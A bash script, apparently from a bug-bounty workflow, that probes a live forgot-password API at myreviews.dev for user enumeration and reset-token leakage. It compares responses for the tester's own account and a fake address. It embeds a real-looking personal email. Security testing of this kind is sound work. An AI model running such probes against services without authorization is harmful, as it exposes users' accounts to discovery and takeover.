#!/usr/bin/env bash
# forgot_pw_enum.sh — enumeration + утечка токена в forgot-password.
# Формат: POST/GET ?email= (установлен в _tools/forgot_pw_formats.sh).
# 2 запроса: существующий (свой) и несуществующий.
#
# Usage: bash _tools/forgot_pw_enum.sh   (читать ./.ai-out/forgot_enum.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
PAUSE=2.0
NE="no-such-user-alxpv-$(date +%s)@yandex.ru"

echo "=== FORGOT-PASSWORD ENUM $(date -Is) ==="

echo
echo "--- E1 существующий (ACC2)"
curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Length: 0' \
  "$API/user/forgot-password?email=alekparamonoff474@gmail.com" -o /tmp/fe1.json -w 'http=%{http_code} bytes=%{size_download}\n'
cat /tmp/fe1.json; echo; sleep $PAUSE

echo
echo "--- E2 несуществующий ($NE)"
curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Length: 0' \
  "$API/user/forgot-password?email=$NE" -o /tmp/fe2.json -w 'http=%{http_code} bytes=%{size_download}\n'
cat /tmp/fe2.json; echo

echo
echo "=== Сравнение ==="
if cmp -s /tmp/fe1.json /tmp/fe2.json; then
  echo "ответы ИДЕНТИЧНЫ -> enumeration через этот эндпоинт не подтверждён"
else
  echo "ответы РАЗЛИЧАЮТСЯ -> см. выше (enumeration; сам по себе вне scope)"
fi
echo
echo "Признак утечки токена: в теле есть token/reset-ссылка. Проверка:"
grep -oiE '(token|reset|hash|code)[^,}]{0,60}' /tmp/fe1.json || echo "  токена в ответе нет"
echo
echo "=== END ==="
